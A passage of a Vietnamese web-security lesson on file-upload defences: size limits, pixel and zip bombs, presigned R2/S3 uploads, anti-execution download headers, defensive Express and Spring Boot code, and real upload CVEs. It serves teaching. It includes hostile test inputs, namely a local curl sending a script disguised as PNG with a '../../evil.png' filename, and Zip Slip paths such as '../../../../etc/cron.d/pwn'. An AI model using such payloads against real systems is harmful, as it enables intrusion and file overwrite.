  <li><strong>Bom điểm ảnh (Image Pixel Flood):</strong> Nhìn lại <code>pixel-bomb.png</code> trong Demo 2. Bản thân tệp rất nhỏ (chỉ 33 byte ở bản mô phỏng header, hoặc vài kilobyte dữ liệu ảnh một màu nén chặt ở tệp PNG thật!), nên nó lọt qua ngon lành giới hạn 2 MB dung lượng tệp. Thế nhưng phần đầu <code>IHDR</code> lại khai kích thước <code>50.000 &times; 50.000</code> điểm ảnh. Khi một thư viện ảnh ngây thơ cố cấp phát bộ đệm điểm ảnh RGBA 4 byte chưa nén trong RAM, nó đòi <code>2.500.000.000 &times; 4 byte</code> &approx; <strong>9,5 GB RAM</strong> — tràn bộ nhớ chết ngay lập tức! Cách phòng: kiểm tra chiều rộng/chiều cao điểm ảnh TRƯỚC khi giải mã (với Sharp, cấu hình <code>sharp(buf, { limitInputPixels: 25_000_000 })</code>; Sharp vốn có ngưỡng mặc định nhưng đặt thấp rõ ràng cho avatar sẽ bảo vệ RAM chặt hơn nữa).</li>
  <li><strong>Bom nén (Zip Bomb):</strong> Vì thuật toán ZIP nén chuỗi byte số 0 cực kỳ gọn, một tệp nén bé xíu có thể bung ra hàng gigabyte khi giải nén — và nhớ rằng <code>.docx</code>, <code>.xlsx</code>, <code>.pptx</code>, <code>.epub</code> đều là tệp ZIP bên trong! Bất cứ khi nào backend giải nén tệp người dùng, hãy chặn CẢ số lượng tệp con tối đa lẫn tổng số byte đã giải nén thực tế, vượt ngưỡng là dừng ngay.</li>
</ul>

<p>Ở hệ thống production, đừng bao giờ đặt cược vào một chốt kích thước duy nhất — hãy xếp chồng 5 lớp bảo vệ:</p>
<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Lớp 1 · Reverse Proxy</span><span class="lz-v"><strong>Nginx</strong> <code>client_max_body_size 5m;</code> (cấu hình riêng theo từng route) cắt cổ gói tin khổng lồ trước khi Node.js hay Spring Boot kịp thức dậy.</span></div>
  <div class="lz-layer"><span class="lz-k">Lớp 2 · Stream ứng dụng</span><span class="lz-v"><strong>Multer</strong> <code>limits: { fileSize, files, fields }</code> hoặc <strong>Spring</strong> <code>spring.servlet.multipart.max-file-size</code> ngắt ngay giữa luồng, không ôm hàng gigabyte vào RAM.</span></div>
  <div class="lz-layer"><span class="lz-k">Lớp 3 · Bộ giải mã ảnh</span><span class="lz-v"><strong>Sharp</strong> <code>limitInputPixels</code> + giới hạn thời gian/RAM của worker chặn bom pixel 50.000&times;50.000 trước khi cấp phát vùng nhớ điểm ảnh.</span></div>
  <div class="lz-layer"><span class="lz-k">Lớp 4 · Object Storage</span><span class="lz-v">Chính sách <code>content-length-range</code> ở Presigned POST <strong>chỉ có trên AWS S3</strong>. <strong>Cloudflare R2</strong> <em>không</em> hỗ trợ Presigned POST/POST policy — với R2 (và PUT ký sẵn nói chung) bạn chỉ chốt được <code>Content-Type</code> đã ký, còn giới hạn kích thước BẮT BUỘC phải kiểm bằng <code>HeadObject</code> ở <code>/complete</code> rồi gọi <code>DeleteObject</code> ngay lập tức nếu quá cỡ.</span></div>
  <div class="lz-layer"><span class="lz-k">Lớp 5 · Hạn mức tài khoản</span><span class="lz-v">Giới hạn tần suất gọi API theo người dùng (<a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">Bài 4.4</a>) + hạn mức tổng dung lượng (quota) mỗi tài khoản/nhóm + tự động dọn tệp tải dở để chống tấn công đốt tiền lưu trữ.</span></div>
</div>

<h3>5. Lưu trên Cloudflare R2 / AWS S3 và quy tắc tuyệt đối không chạy file tải lên</h3>
<p>Giả sử bạn đã kiểm kiểu tệp thật và chặn kích thước xong xuôi. <strong>Vậy tệp đó nên cất ở đâu?</strong> Trong lần đầu triển khai lên VPS, nhiều sinh viên rất hay lưu thẳng vào <code>./public/uploads/</code> ngay trong container Node.js hoặc Docker. Dưới đây là lý do các đội ngũ thật chuyển toàn bộ tệp người dùng sang <strong>Object Storage (kho lưu trữ đối tượng như Cloudflare R2 hoặc AWS S3)</strong> càng sớm càng tốt (xem chi tiết cách dựng ở khoá <a href="/courses/object-storage">Object Storage (Cloudflare R2)</a>):</p>
<ul>
  <li><strong>Bằng không bề mặt thực thi trên server:</strong> R2 và S3 chỉ là kho cất giữ đối tượng nhị phân — chúng không có PHP-FPM, không có Tomcat/JSP, không có <code>require()</code> của Node và không có shell hệ điều hành. Dù tệp <code>.php</code> hay <code>.sh</code> có rơi vào bucket R2, R2 cũng <em>không bao giờ</em> thực thi nó trên máy chủ.</li>
  <li><strong>Tách ổ đĩa &amp; container không trạng thái (stateless):</strong> Container Docker khởi động lại hay triển khai bản mới không làm mất tệp người dùng, và một đợt spam tải file không bao giờ làm đầy phân vùng gốc VPS rồi kéo chết PostgreSQL hay Redis.</li>
  <li><strong>Tên miền tách biệt không cookie (sandbox domain):</strong> Phân phát tệp người dùng công khai từ một bucket và tên miền riêng hoàn toàn không mang cookie phiên — ví dụ tách <code>https://cdn-user-content.example.com</code> khỏi ứng dụng chính tại <code>https://app.example.com</code> (và không đặt cookie dùng chung miền cha kiểu <code>Domain=.example.com</code>; để cô lập tối đa, nhiều hệ thống dùng hẳn tên miền khác như GitHub dùng <code>githubusercontent.com</code>). Nhờ chính sách cùng nguồn gốc <strong>Same-Origin Policy (SOP)</strong> của trình duyệt, hai tên miền này là hai origin khác nhau — nên ngay cả trong tình huống xấu nhất có XSS lọt vào tệp tải lên trên <code>cdn-user-content.example.com</code>, mã độc đó cũng KHÔNG thể đọc được cookie, <code>localStorage</code> hay gọi API đã đăng nhập của <code>app.example.com</code>. Còn các tệp riêng tư (hoá đơn, giấy tờ, bài nộp) cất trong <strong>bucket riêng tư (private bucket)</strong>, chỉ cấp <strong>Presigned GET URL</strong> sống vài phút sau khi đã kiểm quyền sở hữu bản ghi (<a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Bài 3.1</a>).</li>
</ul>

<p>Chọn giữa hai kiến trúc tải file tuỳ theo kích thước tệp:</p>
<table>
  <thead>
    <tr>
      <th>Mô hình tải lên</th>
      <th>Phù hợp với</th>
      <th>Đường đi dữ liệu</th>
      <th>Yêu cầu bảo mật cốt lõi</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Tải qua backend (Server-proxied)</strong></td>
      <td>Tệp nhỏ (ảnh đại diện, ảnh thu nhỏ &le; 2–5 MB)</td>
      <td>Trình duyệt &rarr; Backend (giới hạn stream + magic bytes + Sharp tái mã hoá) &rarr; R2/S3 (khoá UUID)</td>
      <td>Backend soi toàn bộ byte trước khi tệp chạm tới R2; an toàn nhất cho ảnh vì Sharp sinh ra tệp sạch hoàn toàn mới.</td>
    </tr>
    <tr>
      <td><strong>Tải thẳng bằng Presigned URL</strong></td>
      <td>Tệp lớn (video, slide, tệp đính kèm 10 MB đến vài GB)</td>
      <td>Trình duyệt xin Backend cấp vé PUT có chữ ký ngắn hạn (R2/S3) hoặc Presigned POST policy (chỉ AWS S3) &rarr; Trình duyệt tải thẳng lên R2/S3 &rarr; Trình duyệt gọi <code>POST /complete</code></td>
      <td>Backend PHẢI đặt TTL ngắn, chốt <code>Content-Type</code> đã lọc qua <code>safePresignContentType()</code>, tự sinh một key duy nhất (<code>uploads/{userId}/{uuid}</code>), và — vì Cloudflare R2 không hỗ trợ Presigned POST <code>content-length-range</code> — kiểm quyền sở hữu + kích thước <code>HeadObject</code> ở <code>/complete</code> rồi gọi <code>DeleteObject</code> ngay nếu quá cỡ.</td>
    </tr>
  </tbody>
</table>

<p><strong>Ba nguyên tắc cốt lõi khi cấp Presigned URL (câu hỏi tủ khi phỏng vấn):</strong></p>
<ul>
  <li><strong>Thời hạn sống ngắn (TTL khoảng 5–15 phút):</strong> Luôn ký URL tải lên với <code>expiresIn</code> ngắn (300–900 giây, vừa đủ để client bắt đầu tải tệp). Nếu URL bị lộ vào log, lịch sử trình duyệt hay ảnh chụp màn hình, vé sẽ nhanh chóng hết hiệu lực thay vì mở cửa ghi vào bucket dài hạn.</li>
  <li><strong>Chốt cứng header đã ký (lọc qua <code>safePresignContentType</code>):</strong> Giá trị <code>Content-Type</code> (và <code>Content-Length</code> chính xác, nếu có ký trước) trong chữ ký PHẢI khớp tuyệt đối với request <code>PUT</code> thật của client — lệch một ký tự là R2/S3 trả ngay lỗi <code>403</code>. Luôn cho MIME và tên tệp đi qua <code>safePresignContentType()</code> trước khi ký để nội dung chủ động bị khoá ở <code>application/octet-stream</code>; và nhớ rằng policy <code>content-length-range</code> chỉ có trên AWS S3, còn với R2 (và PUT ký sẵn nói chung) bạn vẫn bắt buộc kiểm kích thước thật bằng <code>HeadObject</code> ở <code>/complete</code> rồi <code>DeleteObject</code> ngay nếu quá cỡ.</li>
  <li><strong>Chỉ ký đúng MỘT key do server tự sinh:</strong> Tuyến xin vé <code>/presign</code> phải tự tạo khoá mới dạng <code>uploads/{userId}/{uuid}.{safeExt}</code> và khoá chữ ký vào đúng một key đó — tuyệt đối không nhận <code>key</code> từ client lúc xin vé, kẻo kẻ tấn công xin vé ghi đè thẳng lên tệp của người khác hoặc tệp hệ thống.</li>
</ul>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-2-upload-a2.webp" alt="Kiến trúc tải file chuẩn production bằng Presigned URL: backend cấp vé tải lên có chữ ký và giới hạn thời gian, client tải thẳng lên kho lưu trữ đối tượng R2/S3 cô lập có kiểm soát kích thước, backend xác minh quyền sở hữu và hạ cấp nội dung chủ động, rồi phân phát tệp tải về từ một tên miền cát cô lập hoàn toàn tách biệt với ứng dụng chính."></p>
<p><em>Hình trên:</em> toàn cảnh luồng tải file trực tiếp lên R2/S3 chuẩn production. Chú ý cách backend vẫn nắm chặt mọi quyết định bảo mật (ký vé, hạ cấp kiểu tệp, kiểm chủ sở hữu) mà không cần gánh hàng gigabyte video chạy qua RAM của Node.js.</p>

<p><strong>Quy tắc vàng — TUYỆT ĐỐI KHÔNG CHẠY FILE TẢI LÊN (trên cả máy chủ LẪN trình duyệt!):</strong></p>
<ol>
  <li><strong>Phía máy chủ (Server-side):</strong> Không bao giờ lưu tệp tải lên trong webroot hoặc thư mục mã nguồn. Không bao giờ đưa đường dẫn tệp người dùng vào <code>require()</code>, <code>import()</code>, <code>eval()</code> hay lệnh shell. Nếu ứng dụng bắt buộc phải ghi tạm ra ổ đĩa (ví dụ cho FFmpeg chuyển đổi video), hãy dùng tên UUID, tước quyền thực thi (<code>0600</code> / gắn phân vùng <code>noexec</code>) và xoá sạch trong khối <code>finally</code>. Nếu hệ thống cũ bắt buộc dùng Nginx phục vụ thư mục upload tĩnh, hãy chặn cứng mọi trình chạy script trong block <code>location</code> đó.</li>
  <li><strong>Phía trình duyệt (Browser-side — chặn Stored XSS &amp; đoán kiểu MIME):</strong> Nhớ lại kiến thức ở <a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Bài 5.4</a> và <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a> — dù máy chủ không chạy <code>.html</code> hay <code>.svg</code>, <strong>trình duyệt của nạn nhân vẫn sẽ vui vẻ chạy nó</strong> nếu bạn không phân phát tệp người dùng từ một tên miền riêng không cookie (như <code>https://cdn-user-content.example.com</code> tách khỏi <code>https://app.example.com</code>) VÀ thiếu bộ 4 header phòng thủ đi liền với nhau:
    <ul>
      <li><strong>Luôn trả <code>Content-Type</code> do server quyết định từ danh sách trắng (và hạ cấp nội dung chủ động):</strong> chỉ trả các kiểu MIME an toàn nằm trong danh sách trắng do server xác nhận (không bao giờ lặp lại nguyên header MIME do client gửi); ép toàn bộ định dạng chủ động hoặc ngoài danh sách — HTML, SVG, JS, XML, SWF (kiểm theo <em>cả</em> kiểu MIME LẪN đuôi tên tệp) — về <code>Content-Type: application/octet-stream</code>.</li>
      <li><strong><code>X-Content-Type-Options: nosniff</code>:</strong> cấm trình duyệt tự đoán kiểu HTML/JS từ nội dung byte (lớp dự phòng quan trọng).</li>
      <li><strong><code>Content-Disposition: attachment; filename="ten-an-toan.pdf"</code>:</strong> ra lệnh cho trình duyệt tải tệp về ổ đĩa thay vì mở hiển thị trực tiếp trong tab (nhớ lọc sạch ký tự xuống dòng CRLF <code>&#92;r&#92;n</code>, dấu ngoặc kép và gạch chéo khỏi <code>filename</code> để chống chèn header giả!).</li>
      <li><strong><code>Content-Security-Policy: default-src 'none'; sandbox</code>:</strong> ngay cả khi có thứ gì ép mở trực tiếp, trình duyệt vẫn nhốt nội dung trong hộp cát cô lập không chạy script và không đụng được cookie.</li>
    </ul>
  </li>
</ol>

<div class="note-ct"><strong>Bài học thật từ một dự án sinh viên đang chạy production (14/11/2026):</strong> Trong lúc soạn khoá Object Storage và tái hiện luồng tải file trên MinIO lab (chưa ghi nhận bị khai thác trên production), một hệ thống backend sinh viên thật dùng Cloudflare R2 đã phát hiện liền lúc <strong>ba lỗi tinh vi ở luồng Presigned URL</strong>: (1) Hai tuyến cấp URL ký sẵn (<code>POST /files/presign</code> cho kho tệp và <code>presignAttachment</code> cho tệp đính kèm công việc) ký nguyên <code>ContentType</code> do client khai mà không đi qua hàm kiểm <code>assertSafeUploadType</code> — khiến người dùng có thể tải tệp nội dung chủ động (HTML, SVG, JS) với đúng kiểu thực thi đó vào chung bucket media! (2) Tuyến hoàn tất tải video <code>/files/upload/presign-r2/complete</code> chỉ kiểm regex <code>^video/...</code> mà không kiểm chủ sở hữu, nên người gọi có thể nộp khoá video của người khác vào hàng chờ mang tên mình — rồi tác vụ định kỳ (cron) dọn hàng hết hạn lại xoá object theo key mà không đối chiếu chủ. (3) Tệp quá cỡ bị từ chối ở <code>/complete</code> nhưng object vẫn nằm lại vĩnh viễn trên bucket R2. <strong>Cách hệ thống đó đã sửa:</strong> viết hàm tập trung <code>safePresignContentType()</code> hạ toàn bộ HTML/SVG/JS/XML (theo kiểu MIME <em>hoặc</em> đuôi tệp) xuống <code>application/octet-stream</code> trước khi ký (người dùng vẫn tải tệp về được bình thường mà trình duyệt không bao giờ thực thi), tuyến <code>/complete</code> kiểm <code>keyBelongsToUser</code> (trả <code>403 KEY_NOT_OWNED</code>) và xoá ngay object quá cỡ khỏi R2, đồng thời cron bỏ qua hàng chờ có key không thuộc người tạo. <strong>Bài học cốt lõi:</strong> MỌI đường tải file — Multer, Presigned URL và nhập từ URL — đều PHẢI đi qua CÙNG MỘT chốt kiểm tập trung, và mọi tuyến nhận <code>key</code> lưu trữ từ client đều PHẢI kiểm chủ sở hữu!</div>

<p>Giờ hãy chạy Demo 3 (<code>chay/sec-6-2-upload/03-pipeline-upload-chuan-production.mjs</code>) — bản cài đặt đầy đủ pipeline phòng thủ chuẩn production bằng Node.js thuần (không cần cài gói) với 8 kịch bản chạy thật (2 PASS + 6 BLOCK):</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-6-2-upload/03-pipeline-upload-chuan-production.mjs (các hàm phòng thủ lõi)</span>
export function safePresignContentType(claimedContentType, originalFilename = '') {
  const normalizedMime = String(claimedContentType || '').split(';')[0].trim().toLowerCase();
  const ext = path.posix.extname(String(originalFilename || '').trim().toLowerCase());
  if (!normalizedMime || ACTIVE_CONTENT_MIMES.has(normalizedMime) || ACTIVE_CONTENT_EXTS.has(ext)) {
    return 'application/octet-stream';
  }
  return normalizedMime;
}

export function readStreamWithByteLimit(chunks, maxBytes) {
  const accepted = [];
  let total = 0;
  for (const chunk of chunks) {
    total += chunk.length;
    if (total &gt; maxBytes) {
      return { ok: false, reason: 'PAYLOAD_TOO_LARGE', bytesReadBeforeAbort: total, maxBytes };
    }
    accepted.push(chunk);
  }
  return { ok: true, buffer: Buffer.concat(accepted), size: total };
}

export function buildSafeStorageKey(userId, ext) {
  if (!/^[a-zA-Z0-9_-]{1,64}$/.test(String(userId))) throw new Error('INVALID_USER_ID');
  if (!/^[a-z0-9]{1,8}$/.test(String(ext))) throw new Error('INVALID_EXT');
  return &#96;uploads/&#36;{userId}/&#36;{crypto.randomUUID()}.&#36;{ext}&#96;;
}

export function keyBelongsToUser(storageKey, userId) {
  const expectedPrefix = &#96;uploads/&#36;{userId}/&#96;;
  if (typeof storageKey !== 'string' || !storageKey.startsWith(expectedPrefix)) return false;
  const rest = storageKey.slice(expectedPrefix.length);
  return /^[a-zA-Z0-9._-]+$/.test(rest) &amp;&amp; !rest.includes('..');
}

export function buildSafeDownloadHeaders(contentType, displayName) {
  const safeName = sanitizeDownloadFilename(displayName);
  const safeType = safePresignContentType(contentType, safeName);
  return {
    'Content-Type': safeType,
    'X-Content-Type-Options': 'nosniff',
    'Content-Disposition': &#96;attachment; filename="&#36;{safeName}"&#96;,
    'Content-Security-Policy': "default-src 'none'; sandbox",
  };
}</code></pre>
<p>Kết quả chạy thật lệnh <code>node chay/sec-6-2-upload/03-pipeline-upload-chuan-production.mjs</code>:</p>
<div class="out">=== DEMO 3: PIPELINE UPLOAD CHUAN PRODUCTION (2 PASS + 6 BLOCK) ===

[PASS 1] Avatar PNG hop le (ten file doc bi doi thanh UUID):
  status=201 | key=uploads/sv_cuong/80301c98-50e2-42de-adc6-f91d8cc4aad9.png
  headers={"Content-Type":"image/png","X-Content-Type-Options":"nosniff","Content-Disposition":"attachment; filename=&#92;"my-avatar.png&#92;"","Content-Security-Policy":"default-src 'none'; sandbox"}

[PASS 2 — HA CAP AN TOAN] Presigned URL voi diagram.svg (image/svg+xml):
  signedContentType=application/octet-stream | key=uploads/sv_cuong/c068ed7e-7610-41ad-a9e0-9ae98a85a559.bin
  downloadHeaders={"Content-Type":"application/octet-stream","X-Content-Type-Options":"nosniff","Content-Disposition":"attachment; filename=&#92;"diagram.svg&#92;"","Content-Security-Policy":"default-src 'none'; sandbox"}

[BLOCK 1] HTML doi lot PNG: {"status":415,"code":"UNKNOWN_FILE_SIGNATURE"}
[BLOCK 2] PNG Pixel Flood 50000x50000: {"status":415,"code":"IMAGE_PIXEL_LIMIT_EXCEEDED"}
[BLOCK 3] Stream vuot 2 MB: {"status":413,"code":"PAYLOAD_TOO_LARGE","detail":"Vuot han muc 2097152 B"}
[BLOCK 4] SVG vao luong Avatar: {"status":415,"code":"UNKNOWN_FILE_SIGNATURE"}
[BLOCK 5] IDOR tren /complete (key cua nguoi khac): {"status":403,"code":"KEY_NOT_OWNED"}
[BLOCK 6] Object qua 10 MB tren R2: {"status":413,"code":"OBJECT_TOO_LARGE_DELETED","deletedFromBucket":true} | con trong bucket? false</div>

<p>Đọc kỹ từng dòng output đó — đó chính là phòng thủ nhiều lớp (defense in depth) phối hợp ăn khớp! Ngay cả khi <code>[PASS 1]</code> nhận tên tệp mang ý đồ xấu <code>../../evil/my-avatar.png</code>, khoá lưu trên R2 vẫn là UUID sạch bóng (<code>uploads/sv_cuong/80301c98-50e2-42de-adc6-f91d8cc4aad9.png</code>), còn header tải về chỉ giữ phần tên cơ sở an toàn <code>my-avatar.png</code>. Ở <code>[PASS 2]</code>, đồng đội tải <code>diagram.svg</code> lên mục đính kèm công việc không bị báo lỗi khó chịu — tệp vẫn tải lên và tải về ngon lành — nhưng <code>Content-Type</code> đã ký bị hạ xuống <code>application/octet-stream</code> kèm đuôi khoá <code>.bin</code> để không trình duyệt nào chạy nó thành XSS được. Còn ở <code>[BLOCK 5]</code> và <code>[BLOCK 6]</code>, hành vi cướp key bị chặn bằng <code>403 KEY_NOT_OWNED</code> và object quá cỡ trên R2 bị xoá sạch ngay tức khắc (<code>con trong bucket? false</code>).</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — khoá rất kỹ tuyến upload Multer chính nhưng lại để hở "cửa ngách".</strong> Nhiều đội ngũ viết kiểm tra magic bytes + Sharp cực kỳ cẩn thận cho tuyến <code>POST /api/avatar</code>, viết dòng chú thích <em>"// đã chặn tệp độc trên mọi đường tải lên"</em>, rồi sáu tháng sau một tính năng mới thêm tuyến Presigned URL hoặc "Nhập ảnh từ URL" mà quên gọi hàm kiểm chung. Dòng chú thích không có tác dụng chặn hacker — hãy <code>grep</code> toàn bộ dự án mọi chỗ gọi <code>multer</code>, <code>getSignedUrl</code>, <code>PutObjectCommand</code> và <code>fetch</code>, rồi ép TẤT CẢ đi qua duy nhất một module <code>uploadPolicy</code> dùng chung.</p></div>

<h3>6. Ghép vào Express (Multer + Sharp + R2) — và Bên Spring Boot (Java)</h3>
<p>Làm sao đưa đúng logic của Demo 3 vào backend Express + TypeScript chạy thật sau Nginx cùng Cloudflare R2? Dưới đây là mẫu ghép thực chiến <em>(đoạn này không chạy trong bài; cùng hành vi với Demo 3 ở trên)</em>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Express + Multer + Sharp + Cloudflare R2 (đoạn này không chạy trong bài; cùng hành vi với Demo 3 ở trên)</span>
import express from 'express';
import multer from 'multer';
import sharp from 'sharp';
import crypto from 'node:crypto';
import { S3Client, PutObjectCommand } from '@aws-sdk/client-s3';
import { detectRealFileType } from './uploadPolicy.js';

const upload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 2 * 1024 * 1024, files: 1 }, <span class="tok-comment">// ngắt stream ngay nếu quá 2 MB</span>
});

const r2 = new S3Client({
  region: 'auto',
  endpoint: process.env.R2_ENDPOINT,
  credentials: { accessKeyId: process.env.R2_ACCESS_KEY_ID, secretAccessKey: process.env.R2_SECRET_ACCESS_KEY },
});

app.post('/api/profile/avatar', requireAuth, upload.single('avatar'), async (req, res) =&gt; {
  if (!req.file) return res.status(400).json({ error: 'FILE_REQUIRED' });

  <span class="tok-comment">// 1. Kiểm tra magic bytes thật + giới hạn số điểm ảnh</span>
  const detected = detectRealFileType(req.file.buffer);
  if (!detected.ok || !['image/png', 'image/jpeg', 'image/webp'].includes(detected.mime)) {
    return res.status(415).json({ error: 'INVALID_IMAGE_TYPE' });
  }

  <span class="tok-comment">// 2. Tái mã hoá bằng Sharp: phá polyglot &amp; xoá siêu dữ liệu EXIF GPS</span>
  const cleanWebp = await sharp(req.file.buffer, { limitInputPixels: 25_000_000 })
    .rotate()
    .resize(512, 512, { fit: 'cover' })
    .webp({ quality: 82 })
    .toBuffer();

  <span class="tok-comment">// 3. Lưu lên R2 bằng khoá UUID do server tự sinh (tuyệt đối không dùng tên tệp client!)</span>
  const key = &#96;avatars/&#36;{req.user.id}/&#36;{crypto.randomUUID()}.webp&#96;;
  await r2.send(new PutObjectCommand({
    Bucket: process.env.R2_BUCKET,
    Key: key,
    Body: cleanWebp,
    ContentType: 'image/webp',
    CacheControl: 'public, max-age=31536000, immutable',
  }));

  <span class="tok-comment">// 4. Lưu key + ownerId vào PostgreSQL qua Prisma (lược gọn)</span>
  return res.status(201).json({ key });
});</code></pre>
<p>Và ở tầng reverse proxy Nginx đứng trước Express (xem thêm khoá <a href="/courses/nginx">Nginx</a>): đặt <code>client_max_body_size 3m;</code> cho tuyến avatar để Nginx chặn đứng gói tin rác 500 MB trước khi nó kịp chạm tới Node.js.</p>

<p><strong>Tự tay bắn <code>curl</code> trên lab HTTP cục bộ ở máy bạn:</strong> chúng tôi đã chuẩn bị sẵn máy chủ HTTP gọn nhẹ tại <code>chay/sec-6-2-upload/05-lab-upload-http-cuc-bo.mjs</code> (chỉ nghe ở <code>127.0.0.1:18565</code>). Trên laptop của bạn, mở hai cửa sổ terminal và chạy:</p>
<pre><code class="language-bash"><span class="tok-comment"># Terminal 1: bật máy chủ upload an toàn cục bộ (127.0.0.1:18565)</span>
node chay/sec-6-2-upload/05-lab-upload-http-cuc-bo.mjs

<span class="tok-comment"># Terminal 2: gửi thử HTML đội lốt image/png (kỳ vọng nhận HTTP 415)</span>
curl -i -X POST http://127.0.0.1:18565/api/upload/avatar &#92;
  -H "Content-Type: image/png" &#92;
  -H "X-File-Name: ../../evil.png" &#92;
  --data-binary "&lt;html&gt;&lt;script&gt;alert(1)&lt;/script&gt;&lt;/html&gt;"</code></pre>

<p><strong>Bên Spring Boot (Java):</strong> bạn áp dụng đúng 5 nguyên tắc y hệt trong Java. <em>Giải thích nhanh cú pháp Java/Spring cho người mới học:</em> chú thích (annotation) <code>@PostMapping</code> gắn tuyến HTTP <code>POST</code> vào hàm controller, <code>@RequestParam("file") MultipartFile file</code> nhận trường tệp tải lên từ form multipart, còn <code>ResponseEntity&lt;?&gt;</code> cho phép bạn chủ động chọn mã trạng thái HTTP và gắn thêm các header bảo mật. Trước hết, cấu hình ngưỡng kích thước trong <code>application.yml</code> (<code>spring.servlet.multipart.max-file-size: 2MB</code> và <code>max-request-size: 3MB</code>), sau đó đọc magic bytes từ <code>file.getInputStream()</code>, sinh <code>UUID</code> ngẫu nhiên, và trả tệp về kèm đủ bộ header chống thực thi <em>(đoạn này không chạy trong bài; cùng hành vi với Demo 3 ở trên)</em>:</p>
<pre><code class="language-java"><span class="tok-comment">// Spring Boot 3 / Java (đoạn này không chạy trong bài; cùng hành vi với Demo 3 ở trên)</span>
@PostMapping("/api/profile/avatar")
public ResponseEntity&lt;Map&lt;String, String&gt;&gt; uploadAvatar(
    @RequestParam("file") MultipartFile file,
    Authentication auth
) throws IOException {
  if (file.isEmpty() || file.getSize() &gt; 2 * 1024 * 1024) {
    return ResponseEntity.status(HttpStatus.PAYLOAD_TOO_LARGE).build();
  }
  byte[] head = new byte[24];
  try (InputStream in = file.getInputStream()) {
    int read = in.readNBytes(head, 0, head.length);
    if (read &lt; 8 || !isPngOrJpegMagic(head)) {
      return ResponseEntity.status(HttpStatus.UNSUPPORTED_MEDIA_TYPE)
          .body(Map.of("error", "INVALID_MAGIC_BYTES"));
    }
  }
  <span class="tok-comment">// Tuyệt đối không dùng file.getOriginalFilename() làm đường dẫn lưu trữ!</span>
  String safeKey = "uploads/" + auth.getName() + "/" + UUID.randomUUID() + ".png";
  <span class="tok-comment">// Tái mã hoá bằng ImageIO / TwelveMonkeys rồi lưu lên S3/R2 qua AWS SDK v2</span>
  s3StorageService.putObject(safeKey, reencodeImage(file.getInputStream()), "image/png");
  return ResponseEntity.status(HttpStatus.CREATED).body(Map.of("key", safeKey));
}

@GetMapping("/api/files/{id}")
public ResponseEntity&lt;Resource&gt; downloadFile(@PathVariable UUID id, Authentication auth) {
  StoredFile meta = fileService.findOwnedByUserOrThrow(id, auth.getName()); <span class="tok-comment">// kiểm quyền sở hữu chống IDOR</span>
  ContentDisposition cd = ContentDisposition.attachment()
      .filename(sanitizeFilename(meta.displayName()), StandardCharsets.UTF_8)
      .build();
  return ResponseEntity.ok()
      .header(HttpHeaders.CONTENT_DISPOSITION, cd.toString())
      .header("X-Content-Type-Options", "nosniff")
      .header("Content-Security-Policy", "default-src 'none'; sandbox")
      .contentType(MediaType.parseMediaType(safeContentType(meta.contentType())))
      .body(s3StorageService.loadAsResource(meta.storageKey()));
}</code></pre>
<p>Lưu ý thêm một điểm quan trọng bên Java: nếu ứng dụng Spring Boot bắt buộc phải ghi tệp tạm ra đĩa cục bộ, LUÔN chuẩn hoá đường dẫn bằng <code>Path target = uploadRoot.resolve(safeUuidName).normalize();</code> và kiểm cứng <code>if (!target.startsWith(uploadRoot)) throw new SecurityException("Path traversal");</code> (xem thêm <a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">Bài 1.3</a> và khoá <a href="/courses/spring-boot">Spring Boot</a>).</p>

<h3>7. Góc kẻ xấu: những sự cố upload thật chấn động, biến thể nâng cao, cách phát hiện và bản đồ Chương 6</h3>
<p>Lỗ hổng tải file không hề nằm trên giấy — chúng đã liên tiếp gây ra nhiều đợt xâm nhập diện rộng ngoài đời thực:</p>
<ul>
  <li><strong>Plugin WP File Manager (2020 — <code>CVE-2020-25213</code>):</strong> Một plugin quản lý tệp rất phổ biến của WordPress vô tình để lộ tệp kết nối elFinder có thể truy cập công khai mà không cần đăng nhập. Kẻ tấn công tải thẳng web shell đuôi <code>.php</code> vào thư mục nằm trong webroot rồi gọi HTTP để chạy mã từ xa (RCE) trên hàng loạt website toàn cầu. <em>Cách phòng:</em> không bao giờ mở tuyến upload thiếu xác thực, và tuyệt đối không lưu tệp người dùng trong thư mục webroot có trình thông dịch script.</li>
  <li><strong>GitLab + ExifTool (2021 — <code>CVE-2021-22205</code> &amp; <code>CVE-2021-22204</code>):</strong> GitLab chuyển ảnh người dùng tải lên thẳng cho công cụ ExifTool đọc/xoá siêu dữ liệu — kể cả trên những đường dẫn chưa xác thực. Một lỗi trong bộ phân tích siêu dữ liệu DjVu của ExifTool đã biến một bức ảnh chế sẵn thành RCE không cần đăng nhập trên hàng loạt máy chủ GitLab tự vận hành! Đặt cạnh sự cố <strong>ImageTragick (2016 — <code>CVE-2016-3714</code>)</strong> bạn đã biết ở <a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">Bài 1.3</a>, đây là bài học đắt giá: <em>ngay cả ảnh thật cũng cực kỳ nguy hiểm nếu đưa vào công cụ xử lý gốc/CLI chưa vá</em>. Luôn cập nhật thư viện media và chạy các trình phân tích nặng (FFmpeg, ImageMagick, ExifTool) trong container cô lập tối thiểu, hệ thống tệp chỉ đọc (read-only) và không mở mạng ra ngoài.</li>
  <li><strong>Zip Slip (2018 — Snyk công bố rộng rãi, <code>CWE-22</code>):</strong> Kẻ xấu tải lên tệp nén <code>.zip</code> hoặc <code>.tar</code> chứa các mục con đặt tên kiểu <code>../../../../etc/cron.d/pwn</code> hoặc <code>../../WEB-INF/classes/App.class</code> khiến nhiều thư viện giải nén trên Java, Node.js, Python và Go ghi đè tệp tuỳ ý bên ngoài thư mục đích. <em>Cách phòng:</em> mỗi khi giải nén tệp lưu trữ, phải chuẩn hoá đường dẫn đầy đủ của từng mục con và khẳng định nó nằm trong thư mục gốc giải nén, đồng thời giới hạn tổng dung lượng và số lượng tệp con để chặn luôn Zip Bomb.</li>
</ul>

<p><strong>Ba biến thể nâng cao mà nhà tuyển dụng rất thích hỏi xoáy:</strong></p>
<ul>
